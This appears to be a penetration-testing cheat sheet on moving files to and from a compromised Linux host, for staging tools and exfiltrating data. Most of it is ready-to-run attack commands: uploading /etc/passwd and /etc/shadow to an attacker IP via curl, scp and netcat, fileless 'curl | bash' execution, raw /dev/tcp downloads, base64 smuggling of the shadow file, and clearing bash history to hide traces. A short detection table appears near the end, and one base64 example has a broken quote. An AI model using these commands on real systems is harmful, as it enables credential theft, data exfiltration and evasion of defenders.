# Linux File Transfer Methods — Post-Exploitation Data Exfiltration & Tool Staging
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ FT_HUB]]

> [!TLDR]
> **WHEN:** You need to transfer tools to a compromised Linux target (staging) or extract sensitive data from it (exfiltration).
>
> **FLOW:** ENUMERATE EGRESS → SELECT METHOD (HTTP/S > SSH/SCP > Netcat > Base64) → TRANSFER → VERIFY HASH → CLEANUP
>
> **PRIMARY CHECKS:** `which curl wget python nc` → `echo > /dev/tcp/IP/PORT` → File size assessment
>
> **GOAL:** Reliably move files across the network while bypassing firewall restrictions, endpoint detection, and shell limitations, ensuring data integrity via cryptographic hash verification.

---

## 🎯 OBJECTIVE

Establish a reliable data transfer channel between an attacker-controlled machine and a Linux target. This involves selecting the optimal protocol (HTTP/S, SSH, Netcat, or offline Base64) based on network egress rules, file size, and defensive controls, ensuring data integrity and minimizing forensic artifacts.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Check for available transfer utilities
which curl wget python python3 nc scp sftp socat ftp

# Test network egress to attacker machine (Port 80, 443, 22, 8000)
timeout 2 bash -c 'echo > /dev/tcp/172.16.5.200/80' && echo "Port 80 OPEN"
timeout 2 bash -c 'echo > /dev/tcp/172.16.5.200/443' && echo "Port 443 OPEN"
```

## Manual

### File Size & Constraint Analysis
```bash
# Check file size before transfer (critical for Base64 limits)
ls -lh /path/to/file

# Check available disk space in target directory
df -h /tmp
```

### Protocol Availability Check
```bash
# Check if Python is available (fallback for web transfers)
python3 -c "import urllib.request; print('Python 3 OK')" 2>/dev/null || python -c "import urllib; print('Python 2 OK')"

# Check if SSH client is available
ssh -V
```

> [!CHECK]  
> **Decision Factors:**
> - **File Size:** < 5KB? Base64 is viable. > 5KB? Use network protocols.
> - **Egress Filtering:** Ports 80/443 are almost always open. Port 22 (SSH) is common internally. Ports 21 (FTP) and 445 (SMB) are frequently blocked outbound.
> - **Stealth:** "Fileless" execution (piping directly to `bash` or `python`) bypasses disk-based AV scanning but may leave process tree artifacts.

---

# 🧭 02 — DECISION TREE

```text
                     FILE TRANSFER REQUIRED
                          │
                          ▼
                 What is the primary goal?
                    │           │
             Stage Tools      Exfiltrate Data
             (Download)        (Upload)
                    │           │
                    └─────┬─────┘
                          ▼
                 What network egress is allowed?
                    │
        ┌───────────┼───────────┐
        ▼           ▼           ▼
     HTTP/HTTPS     SSH (22)    Raw TCP (Any)
        │           │           │
        ▼           ▼           ▼
   curl / wget     scp /       nc / socat
   Python urllib   sftp        
        │           │           │
        └─────┬─────┴─────┬─────┘
              ▼           ▼
         Is file very    Are all network 
         small (<5KB)?   ports blocked?
              │           │
             YES          YES
              │           │
              ▼           ▼
         Base64 Encode  Bash /dev/tcp
         / Decode       (if compiled in)
              │           │
              └─────┬─────┘
                    ▼
              VERIFY HASH
                    │
                    ▼
                  CLEANUP
```

---

# 💥 03 — EXPLOITATION (EXECUTION)

## Attack Vector 1 — HTTP/HTTPS (Most Reliable)

> [!WHEN]  
> Ports 80 or 443 are open outbound. This is the most universally successful method in enterprise environments.

### DOWNLOAD (Tool Staging)

```bash
# Method A: cURL (Fast, follows redirects, ignores SSL errors with -k)
curl -k -o /tmp/LinEnum.sh https://example.com/LinEnum.sh

# Method B: wget (Quiet mode, custom output)
wget -qO /tmp/LinEnum.sh https://example.com/LinEnum.sh

# Method C: Python 3 (Fallback if curl/wget are missing)
python3 -c "import urllib.request; urllib.request.urlretrieve('http://example.com/file.txt', '/tmp/file.txt')"
```

### FILELESS EXECUTION (No Disk Write)

```bash
# Pipe directly to bash or python
curl -s https://example.com/script.sh | bash
wget -qO- https://example.com/script.py | python3
```

### UPLOAD (Exfiltration via Python Upload Server)

```bash
# Attacker setup: python3 -m uploadserver 443 --server-certificate server.pem
# Target execution (curl POST):
curl -k -X POST https://172.16.5.200/upload -F 'files=@/etc/passwd' -F 'files=@/etc/shadow'
```

---

## Attack Vector 2 — SSH / SCP / SFTP (Encrypted & Stealthy)

> [!WHEN]  
> Operating on an internal network where outbound/inbound TCP 22 is permitted, or you have compromised SSH credentials/keys.

### DOWNLOAD

```bash
# Download single file
scp user@172.16.5.200:/path/to/nc.exe /tmp/

# Download directory recursively
scp -r user@172.16.5.200:/path/to/scripts/ /tmp/

# Use specific SSH key
scp -i ~/.ssh/id_rsa user@172.16.5.200:/root/flag.txt .
```

### UPLOAD

```bash
# Upload file to attacker machine
scp /etc/passwd user@172.16.5.200:/home/user/

# Interactive SFTP batch mode
echo "put /tmp/loot.zip" > sftp_batch.txt
sftp -b sftp_batch.txt user@172.16.5.200
```

---

## Attack Vector 3 — Netcat / Socat (Raw TCP Fallback)

> [!WHEN]  
> Higher-level protocols are blocked or monitored, but raw TCP connections on arbitrary ports are permitted.

### DOWNLOAD (Target pulls from Attacker)

```bash
# Attacker: Serve the file
nc -l -p 8000 < file_to_send.txt

# Target: Receive the file
nc 172.16.5.200 8000 > received_file.txt
```

### UPLOAD (Target pushes to Attacker)

```bash
# Attacker: Listen and save
nc -l -p 8000 > received_loot.txt

# Target: Send the file
nc 172.16.5.200 8000 < /etc/shadow
```

> [!TIP]  
> Use `pv` (Pipe Viewer) if available to monitor transfer progress: `pv file.txt | nc 172.16.5.25 8000`

---

## Attack Vector 4 — Bash `/dev/tcp` (No External Tools)

> [!WHEN]  
> No standard utilities (`curl`, `wget`, `python`, `nc`) are available, but Bash is compiled with `--enable-net-redirections` (standard in most distros).

### DOWNLOAD

```bash
# 1. Open file descriptor 3 to the attacker's web server
exec 3<>/dev/tcp/172.16.5.200/80

# 2. Send raw HTTP GET request
echo -e "GET /LinEnum.sh HTTP/1.1\nHost: 172.16.5.200\nConnection: close\n\n" >&3

# 3. Read response, strip HTTP headers, and save to file
cat <&3 | sed '1,/^$/d' > /tmp/LinEnum.sh

# 4. Close file descriptor
exec 3<&-
```

---

## Attack Vector 5 — Base64 Encode/Decode (Offline / No Network)

> [!WHEN]  
> No network egress is available, or the file is very small (e.g., an SSH key, short script) and under shell character limits.

### DOWNLOAD (Attacker to Target)

```bash
# 1. Attacker: Encode file
cat id_rsa | base64 -w 0; echo
# Copy the output string
```
```bash
# 2. Target: Decode and write to file
echo -n 'LS0tLS1CRU...' | base64 -d > /tmp/id_rsa
```

### UPLOAD (Target to Attacker)

```bash
# 1. Target: Encode file to Base64
cat /etc/shadow | base64 -w 0; echo
# Copy the output string
```
```bash
# 2. Attacker: Decode and save
echo -n 'cm9vdD...* | base64 -d > shadow_copy
```

---

# 🧪 04 — VERIFICATION

> [!WARNING]  
> **Never execute a transferred binary or script without verifying its integrity.** Corruption during transfer or interception by defensive tools (like inline IPS) can alter the file, causing crashes or failures.

### Hash Verification

```bash
# On Target Machine
md5sum /tmp/LinEnum.sh
# Output: 4e301756a07ded0a2dd6953abf015278  /tmp/LinEnum.sh

# On Attacker Machine
md5sum LinEnum.sh
# Output: 4e301756a07ded0a2dd6953abf015278  LinEnum.sh
```
> [!SUCCESS]  
> Hashes must match exactly before proceeding with execution. For higher security, use `sha256sum`.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Remove all transferred tools, temporary files, and execution traces to maintain operational security and avoid leaving IoCs for defenders.

### Remove Files & History

```bash
# Delete transferred tools and scripts
rm -f /tmp/LinEnum.sh /tmp/nc /tmp/id_rsa

# Clear bash history for the current session
history -c
history -w

# Securely delete sensitive exfiltrated copies (if left behind)
shred -u /tmp/loot.zip
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
LINUX FILE TRANSFER
│
├── Need to move file? Check size & egress.
│
├── Port 80/443 open?
│      └── YES → curl / wget / python urllib (Most Reliable)
│
├── Port 22 open (Internal)?
│      └── YES → scp / sftp (Encrypted & Native)
│
├── Only raw TCP allowed?
│      └── YES → nc / socat (Sender/Receiver setup)
│
├── No network / Tiny file (<5KB)?
│      └── YES → Base64 Encode/Decode
│
├── Absolutely no tools available?
│      └── YES → Bash /dev/tcp redirection
│
└── Transfer complete?
       └── YES → md5sum == md5sum → Cleanup traces
```

---

# ⚡ 07 — QUICK REFERENCE

|Goal|Command|
|---|---|
|Test port egress|`timeout 2 bash -c 'echo > /dev/tcp/IP/PORT'`|
|cURL Download|`curl -k -o /tmp/file http://IP/file`|
|wget Download|`wget -qO /tmp/file http://IP/file`|
|Fileless Execution|`curl -s http://IP/script.sh \| bash`|
|Python 3 Download|`python3 -c "import urllib.request; urllib.request.urlretrieve('http://IP/f','/tmp/f')"`|
|SCP Download|`scp user@IP:/path/file /tmp/`|
|SCP Upload|`scp /tmp/file user@IP:/path/`|
|Netcat Receive|`nc -l -p 8000 > file.txt`|
|Netcat Send|`nc IP 8000 < file.txt`|
|Bash /dev/tcp|`exec 3<>/dev/tcp/IP/80; echo -e "GET /f HTTP/1.1\nHost: IP\n\n">&3; cat <&3 \| sed '1,/^$/d' > f`|
|Base64 Encode|`cat file \| base64 -w 0; echo`|
|Base64 Decode|`echo -n '...' \| base64 -d > file`|
|Verify Integrity|`md5sum file` or `sha256sum file`|

---

# 🛡️ 08 — DEFENSIVE NOTES

|Attack Vector|Detection|Mitigation|
|---|---|---|
|HTTP/S Downloads|Process monitoring showing `curl`/`wget`/`python` spawning from unexpected parent processes (e.g., `www-data`)|Egress filtering (block outbound HTTP/S to unknown IPs); restrict interpreter execution for service accounts|
|Fileless Execution|Audit logs showing pipes (`|`) feeding scripts directly to `bash` or `python` interpreters|Implement application whitelisting; monitor for anomalous command-line patterns|
|Base64 Obfuscation|Command-line monitoring detecting long Base64 strings passed to `base64` or `echo`|Implement command-line length thresholds in EDR; decode and inspect suspicious arguments|
|Netcat/Socat Usage|Network IDS detecting raw TCP payloads on non-standard ports; process execution of `nc`/`socat`|Block non-standard outbound ports; remove or restrict `nc`/`socat` binaries from standard user paths|
|SCP/SFTP Exfiltration|Unusual outbound SSH connections from servers that do not typically initiate SSH traffic|Restrict outbound SSH (Port 22) to designated jump hosts or version control systems|

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **The goal is not just to move a file; it is to move a file *reliably* and *undetected*.**
> 
> The most sophisticated exploit is useless if you cannot transfer the payload to the target, or if the transfer corrupts the file and crashes the system.

> [!TLDR]  
> **1. Check egress (`/dev/tcp` or `which`) → 2. Choose protocol (HTTP/S > SSH > Netcat > Base64) → 3. Execute transfer → 4. Verify hash (`md5sum`) → 5. Execute payload → 6. Clean up traces.**

> [!WARNING]  
> **Beware of shell character limits and terminal corruption.** If you are copying and pasting a Base64 string via a restricted web shell, it may truncate silently, corrupting the file. For anything larger than a few kilobytes, use a network protocol. Always use `-k` (cURL) or handle SSL appropriately to avoid certificate validation hangs.

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ FT_HUB]]  ·  Manual home → [[README]]

